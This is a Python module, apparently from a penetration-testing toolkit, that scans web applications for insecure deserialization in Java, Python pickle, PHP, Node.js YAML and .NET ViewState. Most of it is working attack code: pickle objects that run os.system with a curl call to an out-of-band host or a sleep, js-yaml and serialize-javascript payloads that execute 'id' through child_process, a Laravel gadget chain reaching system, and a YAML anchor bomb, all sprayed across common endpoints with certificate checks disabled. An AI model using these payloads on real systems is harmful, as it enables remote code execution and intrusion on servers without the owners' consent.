#!/usr/bin/env python3
"""
deserialization.py - Insecure Deserialization Attack Module

Covers:
- Java serialized object detection (magic bytes 0xaced0005)
- Java deserialization payload delivery (ysoserial gadget chains)
- Python pickle deserialization (OOB-based detection)
- PHP object injection (unserialize)
- Node.js YAML / serialize-javascript deserialization
- ViewState deserialization (.NET)
- Cookie & header magic byte scanning
- OOB callback detection for blind deserialization
"""

import requests
import base64
import re
import sys
import struct
import pickle
import os
import io
from urllib.parse import urljoin
from typing import List, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, payload_hint, evidence=""):
    f = {"module": "deserialization", "severity": severity, "title": title,
         "url": url, "payload_hint": payload_hint, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# Magic Byte / Format Detection
# ─────────────────────────────────────────────────────────

MAGIC_BYTES = {
    b"\xac\xed\x00\x05":        ("Java serialized object",   "CRITICAL"),
    b"rO0AB":                    ("Java serialized (b64)",    "CRITICAL"),
    b"\x80\x02":                 ("Python pickle protocol 2", "CRITICAL"),
    b"\x80\x03":                 ("Python pickle protocol 3", "CRITICAL"),
    b"\x80\x04":                 ("Python pickle protocol 4", "CRITICAL"),
    b"\x80\x05":                 ("Python pickle protocol 5", "CRITICAL"),
    b"O:":                       ("PHP serialized object",    "HIGH"),
    b"a:":                       ("PHP serialized array",     "MEDIUM"),
    b"s:":                       ("PHP serialized string",    "LOW"),
    b"YTox":                     ("PHP serialized (b64)",     "HIGH"),
    b"AAEAAAD":                  (".NET BinaryFormatter",     "CRITICAL"),
    b"\x00\x01\x00\x00\x00\xff\xff\xff\xff": (".NET remoting", "CRITICAL"),
}

VIEWSTATE_PATTERN = re.compile(
    r'<input[^>]+__VIEWSTATE[^>]+value=["\']([^"\']{20,})["\']', re.IGNORECASE)


def scan_response_for_serialized(url: str, response: requests.Response):
    """Check response body, cookies, and headers for serialized data markers."""
    body_bytes = response.content
    body_text = response.text
    headers = response.headers

    # Check raw body
    is_html = "text/html" in (headers.get("Content-Type") or "").lower()
    php_serialized = re.search(rb'(?:^|[;{}"])(?:s:\d+:["{]|a:\d+:[{]|O:\d+:"|i:\d+;)',
                               body_bytes)
    for magic, (label, sev) in MAGIC_BYTES.items():
        if magic in (b"a:", b"s:") and not php_serialized:
            continue
        if magic in (b"a:", b"s:") and is_html:
            continue
        if magic in body_bytes:
            finding(sev, f"Serialized data in response body: {label}",
                    url, f"Magic: {magic.hex()}", body_text[:200])

    # Check cookies
    for cookie in response.cookies:
        val = cookie.value
        try:
            decoded = base64.b64decode(val + "==")
            for magic, (label, sev) in MAGIC_BYTES.items():
                if decoded.startswith(magic):
                    finding(sev, f"Serialized data in cookie '{cookie.name}': {label}",
                            url, f"Cookie value contains {label}", val[:100])
        except Exception:
            pass
        # Check raw cookie value
        for magic, (label, sev) in MAGIC_BYTES.items():
            if val.encode(errors="replace").startswith(magic):
                finding(sev, f"Raw serialized cookie '{cookie.name}': {label}",
                        url, label, val[:100])

    # Check ViewState
    vs_matches = VIEWSTATE_PATTERN.findall(body_text)
    for vs in vs_matches:
        finding("HIGH", ".NET ViewState found — test for deserialization",
                url, "__VIEWSTATE parameter", vs[:80])

    # Check Content-Type for serialization hints
    ct = headers.get("Content-Type", "")
    if any(x in ct for x in ["x-java", "application/octet-stream",
                               "application/x-www-form-urlencoded"]):
        # Could be used for serialized payloads
        pass


def crawl_and_detect(base_url: str, session: requests.Session):
    """Crawl common endpoints and detect serialized data."""
    print(f"\033[1;35m[*] Deserialization detection: {base_url}\033[0m")
    paths_to_check = [
        "/", "/api/", "/login", "/api/auth/login",
        "/profile", "/api/user/profile",
        "/remoting", "/invoker", "/axis2/services",
        "/struts/", "/faces/", "/jsf/",
        "/api/data", "/export",
    ]
    for path in paths_to_check:
        url = urljoin(base_url, path)
        try:
            r = session.get(url, verify=False, timeout=8)
            scan_response_for_serialized(url, r)
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Java Deserialization Payloads
# ─────────────────────────────────────────────────────────

# Pre-generated ysoserial payloads (base64) for common gadget chains
# In practice, generate these with: java -jar ysoserial.jar <chain> 'curl oob.domain'
# These are placeholder structures — replace with actual ysoserial output

JAVA_GADGET_CHAINS = [
    "CommonsCollections1",
    "CommonsCollections2",
    "CommonsCollections3",
    "CommonsCollections4",
    "CommonsCollections5",
    "CommonsCollections6",
    "Spring1",
    "Spring2",
    "Groovy1",
    "BeanShell1",
    "URLDNS",  # DNS-only, safe for detection
    "JRMPClient",
]

# Java serialized object header
JAVA_SERIAL_HEADER = b"\xac\xed\x00\x05"

def craft_java_urldns_payload(oob_domain: str) -> bytes:
    """
    Craft a minimal Java URLDNS deserialization payload for OOB detection.
    This triggers a DNS lookup when deserialized — no code exec.
    Replace with actual ysoserial output for real engagements.
    """
    # Minimal valid Java serialized stream (triggers class lookup)
    # In practice: java -jar ysoserial.jar URLDNS http://oob.domain
    # This is a stub — real payload requires ysoserial
    stub = (
        b"\xac\xed\x00\x05"  # magic + version
        b"\x73"               # TC_OBJECT
        b"\x72"               # TC_CLASSDESC
    )
    # Return stub with OOB domain encoded
    return stub + oob_domain.encode() + b"\x00" * 10


def craft_python_pickle_oob(oob_domain: str, oob_port: int = 80) -> bytes:
    """Generate a Python pickle payload that makes an HTTP request (OOB detection)."""
    class OOBPayload:
        def __reduce__(self):
            cmd = f"curl -s http://{oob_domain}/pickle-rce 2>/dev/null &"
            return (os.system, (cmd,))

    return pickle.dumps(OOBPayload())


def test_java_deserialization(url: str, session: requests.Session,
                               oob_domain: str = None):
    """Test endpoint for Java deserialization vulnerabilities."""
    content_types = [
        "application/x-java-serialized-object",
        "application/octet-stream",
        "application/x-www-form-urlencoded",
    ]

    # Minimal Java serialized stream (just header — will cause ClassNotFoundException)
    test_payload = JAVA_SERIAL_HEADER + b"\x73\x72\x00\x0btest.Payload"

    for ct in content_types:
        try:
            r = session.post(url, data=test_payload,
                             headers={"Content-Type": ct},
                             verify=False, timeout=10)
            body = r.text

            # Look for Java deserialization error signatures
            java_errors = [
                "ClassNotFoundException", "InvalidClassException",
                "java.io.ObjectInputStream", "deserialization",
                "java.lang.ClassCastException", "readObject",
                "org.apache.commons", "ysoserial",
            ]
            for err in java_errors:
                if err.lower() in body.lower():
                    finding("CRITICAL",
                            f"Java deserialization endpoint detected ({ct})",
                            url,
                            f"Error signature: {err}",
                            body[:300])
                    break

            # 500 with specific patterns
            if r.status_code == 500 and "java" in body.lower():
                finding("HIGH",
                        "Potential Java deserialization (500 error on serialized input)",
                        url, f"Content-Type: {ct}", body[:300])
        except Exception:
            pass

    # OOB-based detection
    if oob_domain:
        oob_payload = craft_java_urldns_payload(oob_domain)
        try:
            session.post(url, data=oob_payload,
                         headers={"Content-Type": "application/x-java-serialized-object"},
                         verify=False, timeout=8)
            print(f"   [OOB] Java URLDNS payload sent to {url} — check {oob_domain} for DNS hit")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Python Pickle Deserialization
# ─────────────────────────────────────────────────────────

PICKLE_CONTENT_TYPES = [
    "application/x-pickle", "application/octet-stream",
    "application/python-pickle",
]

PICKLE_COOKIE_NAMES = [
    "session", "data", "cache", "state", "obj", "object", "payload",
]


def craft_pickle_time_payload(delay: int = 3) -> bytes:
    """Pickle payload that sleeps for N seconds (time-based detection)."""
    class TimePayload:
        def __reduce__(self):
            return (os.system, (f"sleep {delay}",))
    return pickle.dumps(TimePayload())


def test_pickle_deserialization(url: str, session: requests.Session,
                                 oob_domain: str = None):
    """Test for Python pickle deserialization in POST body and cookies."""
    print(f"\033[1;35m[*] Python pickle test: {url}\033[0m")

    # Time-based via POST body
    for ct in PICKLE_CONTENT_TYPES:
        payload = craft_pickle_time_payload(3)
        try:
            t0 = __import__("time").time()
            r = session.post(url, data=payload,
                             headers={"Content-Type": ct},
                             verify=False, timeout=15)
            elapsed = __import__("time").time() - t0
            if elapsed >= 3:
                finding("CRITICAL", f"Python pickle RCE (time-based, {elapsed:.1f}s delay)",
                        url, f"Content-Type: {ct}", "sleep(3) caused measurable delay")
        except Exception:
            pass

    # OOB via POST body
    if oob_domain:
        oob_payload = craft_python_pickle_oob(oob_domain)
        for ct in PICKLE_CONTENT_TYPES:
            try:
                session.post(url, data=oob_payload,
                             headers={"Content-Type": ct},
                             verify=False, timeout=8)
                print(f"   [OOB] Pickle payload sent — check {oob_domain} for HTTP hit")
            except Exception:
                pass

    # Try base64 pickle in cookies
    encoded_payload = base64.b64encode(craft_pickle_time_payload(2)).decode()
    for cookie_name in PICKLE_COOKIE_NAMES:
        try:
            t0 = __import__("time").time()
            r = requests.get(url,
                             cookies={cookie_name: encoded_payload},
                             headers=dict(session.headers),
                             verify=False, timeout=12)
            elapsed = __import__("time").time() - t0
            if elapsed >= 2:
                finding("CRITICAL",
                        f"Python pickle RCE via cookie '{cookie_name}' (time-based)",
                        url, f"Cookie {cookie_name}=<b64_pickle>",
                        "sleep(2) caused delay")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# PHP Object Injection
# ─────────────────────────────────────────────────────────

PHP_MAGIC_METHODS = [
    # (description, payload)
    ("stdClass basic",
     'O:8:"stdClass":1:{s:4:"test";s:4:"test";}'),
    ("stdClass with wakeup",
     'O:8:"stdClass":1:{s:5:"field";s:0:"";}'),
    # Common POP chains (framework-specific)
    ("Laravel gadget probe",
     'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":2:{s:9:"*events";O:15:"Faker\\Generator":1:{s:13:"*formatters";a:1:{s:8:"dispatch";s:6:"system";}}s:8:"*event";s:2:"id";}'),
    ("Symfony gadget probe",
     'O:47:"Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter":1:{s:6:"pool_s";O:30:"Symfony\\Component\\Cache\\CacheItem":1:{s:4:"pool";s:4:"test";}}'),
]

PHP_DESER_INDICATORS = [
    "unserialize", "wakeup", "__destruct", "__toString",
    "POP chain", "gadget", "injection", "PHP Notice",
    "PHP Warning", "PHP Fatal error", "Call to undefined method",
]


def test_php_unserialize(url: str, session: requests.Session, oob_domain: str = None):
    """Test for PHP object injection via GET/POST/Cookie parameters."""
    print(f"\033[1;35m[*] PHP unserialize test: {url}\033[0m")

    for desc, payload in PHP_MAGIC_METHODS[:2]:
        # POST body
        for ct in ["application/x-www-form-urlencoded", "application/json"]:
            try:
                if ct == "application/x-www-form-urlencoded":
                    r = session.post(url, data={"data": payload},
                                     headers={"Content-Type": ct},
                                     verify=False, timeout=8)
                else:
                    r = session.post(url, json={"data": payload},
                                     verify=False, timeout=8)
                body = r.text
                for ind in PHP_DESER_INDICATORS:
                    if ind.lower() in body.lower():
                        finding("HIGH", f"PHP object injection indicator: {ind}",
                                url, payload[:100], body[:300])
                        break
            except Exception:
                pass

        # GET param
        try:
            r = session.get(url, params={"data": payload, "object": payload},
                            verify=False, timeout=8)
            for ind in PHP_DESER_INDICATORS:
                if ind.lower() in r.text.lower():
                    finding("HIGH", f"PHP unserialize via GET: {ind}",
                            url, f"?data={payload[:60]}", r.text[:300])
                    break
        except Exception:
            pass

    # OOB via SSRF-triggering PHP payload
    if oob_domain:
        oob_payload = f'O:8:"stdClass":1:{{s:3:"url";s:30:"http://{oob_domain}/php-deser";}}'
        try:
            session.post(url, data={"data": oob_payload}, verify=False, timeout=8)
            print(f"   [OOB] PHP payload sent — check {oob_domain}")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Node.js / YAML Deserialization
# ─────────────────────────────────────────────────────────

YAML_PAYLOADS = [
    # js-yaml.load() arbitrary code execution
    ('!!js/function "function(){return require(\'child_process\')'
     '.execSync(\'id\').toString()}"',
     "js-yaml RCE"),

    # serialize-javascript eval
    ('_$$ND_FUNC$$_function (){return require("child_process")'
     '.execSync("id").toString()}()',
     "serialize-javascript RCE"),

    # YAML anchors bomb (DoS detection)
    ("a: &a [" + "a, " * 100 + "]\nb: *a",
     "YAML anchor bomb"),
]

YAML_CONTENT_TYPES = [
    "application/x-yaml", "text/yaml", "application/yaml",
    "text/x-yaml",
]


def test_node_yaml_deserialization(url: str, session: requests.Session):
    """Test Node.js YAML deserialization endpoints."""
    print(f"\033[1;35m[*] Node.js YAML deserialization: {url}\033[0m")
    for payload, label in YAML_PAYLOADS[:2]:
        for ct in YAML_CONTENT_TYPES:
            try:
                import time as _time
                t0 = _time.time()
                r = session.post(url, data=payload,
                                 headers={"Content-Type": ct},
                                 verify=False, timeout=10)
                elapsed = _time.time() - t0

                # Check response for command output
                if re.search(r'uid=\d+', r.text):
                    finding("CRITICAL",
                            f"Node.js YAML RCE ({label}): command output in response",
                            url, payload[:100], r.text[:300])

                # 500 with JS error
                elif r.status_code == 500 and any(
                    x in r.text for x in ["SyntaxError", "TypeError", "ReferenceError", "yaml"]
                ):
                    finding("MEDIUM",
                            f"YAML parsing error — potential {label} vector",
                            url, payload[:100], r.text[:200])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# .NET ViewState / BinaryFormatter
# ─────────────────────────────────────────────────────────

def test_viewstate(url: str, session: requests.Session):
    """Test .NET ViewState deserialization."""
    try:
        r = session.get(url, verify=False, timeout=10)
    except Exception:
        return

    vs_matches = VIEWSTATE_PATTERN.findall(r.text)
    if not vs_matches:
        return

    print(f"   [.NET] Found ViewState at {url}")
    for vs in vs_matches[:2]:
        try:
            decoded = base64.b64decode(vs + "==")
            # Check for Mac/HMAC validation indicator
            if b"__VIEWSTATEMAC" in r.content or b"EnableViewStateMac" in r.content:
                finding("LOW", ".NET ViewState with MAC validation — test for padding oracle",
                        url, "__VIEWSTATE", f"Value length: {len(vs)}")
            else:
                finding("HIGH",
                        ".NET ViewState without MAC — test for deserialization RCE",
                        url, "__VIEWSTATE (no MAC)",
                        f"Use ysoserial.net with ActivitySurrogateSelectorFromFile chain")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Scan Common Deserialization Entry Points
# ─────────────────────────────────────────────────────────

DESER_PATHS = [
    "/", "/api/", "/login", "/api/auth",
    "/upload", "/api/upload",
    "/import", "/api/import",
    "/restore", "/api/restore",
    "/api/data", "/data",
    "/remoting/", "/invoker/", "/JMXInvokerServlet",
    "/axis/", "/axis2/",
    "/struts/", "/faces/", "/RPC2",
    "/api/session", "/session",
]


def scan_all(base_url: str, session: requests.Session, oob_domain: str = None):
    """Run all deserialization checks across common paths."""
    crawl_and_detect(base_url, session)

    for path in DESER_PATHS:
        url = urljoin(base_url, path)
        try:
            probe = session.get(url, verify=False, timeout=5)
            if probe.status_code in [404, 410]:
                continue
        except Exception:
            continue

        test_java_deserialization(url, session, oob_domain)
        test_pickle_deserialization(url, session, oob_domain)
        test_php_unserialize(url, session, oob_domain)
        test_node_yaml_deserialization(url, session)
        test_viewstate(url, session)


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, oob_domain: str = None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] Deserialization → {target}\033[0m")
        if oob_domain:
            print(f"   OOB domain: {oob_domain}")
        scan_all(target, session, oob_domain)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    oob = None  # Set to your interactsh/Burp Collaborator domain
    results = run(targets, oob_domain=oob)
    print(f"\n[+] {len(results)} findings")
